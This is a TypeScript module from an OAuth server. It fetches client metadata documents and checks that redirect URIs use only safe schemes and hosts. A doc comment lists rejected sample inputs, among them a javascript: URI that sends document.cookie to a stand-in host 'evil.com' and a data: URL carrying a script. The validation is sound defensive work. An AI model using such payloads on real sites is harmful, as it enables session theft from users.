import { msOf, type OAuthClientId, safe } from "@xhire/common";
import { z } from "zod";

/**
 * The apps asking to act as a user, each described by its Client ID Metadata Document: JSON at the
 * address that is its client_id, naming the app and listing where it may send the user back.
 *
 *   GET https://chatgpt.com/oauth/client.json
 *   → { "client_id": "https://chatgpt.com/oauth/client.json", "client_name": "ChatGPT",
 *       "redirect_uris": ["https://chatgpt.com/connector_platform_oauth_redirect"], … }
 */

/** How long the app's server has to send its document. */
const FETCH_TIMEOUT_MS = msOf("5s");

/** The longest document we read, in characters: the 5 KB the spec suggests as a bound. */
const MAX_DOCUMENT_CHARACTERS = 5_000;

/**
 * The hosts a native app's redirect may use over http, on a port of its own each time (RFC 8252
 * §7.3): the machine itself, never one across the network.
 */
const LOOPBACK_HOSTS = ["localhost", "127.0.0.1", "[::1]"];

/**
 * A native app's private-use URI scheme, a domain it owns written backwards (RFC 8252 §7.1), as
 * URL gives a protocol: lower case, with its colon. A scheme with no dot is never one, which leaves
 * out every scheme a browser runs or reads itself:
 *   "com.example.app:" → matches;  "javascript:", "data:", "vbscript:", "file:", "blob:" → none
 */
const PRIVATE_USE_SCHEME = /^[a-z][a-z0-9+-]*(\.[a-z0-9+-]+)+:$/u;

/**
 * Whether an app may send the user back to this address: https anywhere, http only to the machine
 * itself, where a native app listens (RFC 8252 §7.3), or a native app's private-use scheme (§7.1);
 * never with a fragment (RFC 6749 §3.1.2). The consent page sends the browser there from our
 * origin, so any other scheme could run script as us, or send the code across the network in the
 * clear:
 *   "https://claude.ai/api/mcp/auth_callback", "http://127.0.0.1:3118/callback",
 *   "com.example.app:/oauth" → true
 *   "javascript:fetch('//evil.com/'+document.cookie)//", "data:text/html,<script>…",
 *   "http://evil.com/callback", "https://claude.ai/callback#x", "not a url" → false
 */
export function isSafeRedirect(uri: string): boolean {
	const url = URL.parse(uri);
	if (url === null || url.hash !== "") return false;
	if (url.protocol === "https:") return true;
	if (url.protocol === "http:") return LOOPBACK_HOSTS.includes(url.hostname);
	return PRIVATE_USE_SCHEME.test(url.protocol);
}

/** An address an app may send the user back to (isSafeRedirect). */
export const RedirectUriSchema = z.string().refine(isSafeRedirect);

/**
 * The fields we read; a document has many more, which are left out rather than refused. A document
 * listing one unsafe redirect is refused whole: it is no honest app's.
 */
const ClientDocumentSchema = z.object({
	client_id: z.string(),
	/** A name we can't show, blank or not text, is no name: "  " → undefined. */
	client_name: z.string().trim().min(1).optional().catch(undefined),
	redirect_uris: z.array(RedirectUriSchema).min(1),
});

/** An app, as the consent page shows it: named as it names itself, or by its host when it does not. */
export type OAuthClient = {
	id: OAuthClientId;
	name: string;
	/** Where its document is served, which the user can trust over the name: "chatgpt.com". */
	host: string;
	redirectUris: string[];
};

/**
 * The app its document describes; null when the document can't be read in 5 seconds, is over
 * 5 KB, is not one, or names another client_id.
 */
export async function fetchClient(id: OAuthClientId): Promise<OAuthClient | null> {
	const read = await safe(readDocument(id));
	if (read.errored()) return null;
	const document = ClientDocumentSchema.safeParse(read.unwrap());
	if (!document.success || document.data.client_id !== id) return null;

	const host = new URL(id).host;
	return {
		id,
		name: document.data.client_name ?? host,
		host,
		redirectUris: document.data.redirect_uris,
	};
}

/**
 * The document as JSON; throws when it takes over 5 seconds, answers a status outside 2xx or a
 * redirect, which is never followed, or is over 5 KB or not JSON.
 */
async function readDocument(id: OAuthClientId): Promise<unknown> {
	const response = await fetch(id, {
		redirect: "manual",
		signal: AbortSignal.timeout(FETCH_TIMEOUT_MS),
	});
	if (!response.ok) throw new Error(`${id} answered HTTP ${response.status}`);
	const text = await response.text();
	if (text.length > MAX_DOCUMENT_CHARACTERS) throw new Error(`${id} is over 5 KB`);
	return JSON.parse(text);
}

/**
 * Whether the app lists this address to send the user back to: as listed, or a loopback address
 * listed on any port, as a native app (Claude Code) listens on a new port each time:
 *   listed https://claude.ai/api/mcp/auth_callback, the same      → true
 *   listed http://localhost/callback, http://localhost:3118/callback → true
 *   listed https://chatgpt.com/a, https://chatgpt.com/b           → false
 */
export function isListedRedirect({
	client,
	redirectUri,
}: {
	client: OAuthClient;
	redirectUri: string;
}): boolean {
	return client.redirectUris.some(
		(listed) => listed === redirectUri || isSameLoopback({ listed, redirectUri }),
	);
}

/** Whether both are the same http loopback address but for the port. */
function isSameLoopback({ listed, redirectUri }: { listed: string; redirectUri: string }): boolean {
	const listedUrl = URL.parse(listed);
	const askedUrl = URL.parse(redirectUri);
	if (listedUrl === null || askedUrl === null) return false;
	return (
		listedUrl.protocol === "http:" &&
		LOOPBACK_HOSTS.includes(listedUrl.hostname) &&
		askedUrl.protocol === listedUrl.protocol &&
		askedUrl.hostname === listedUrl.hostname &&
		askedUrl.pathname === listedUrl.pathname &&
		askedUrl.search === listedUrl.search
	);
}
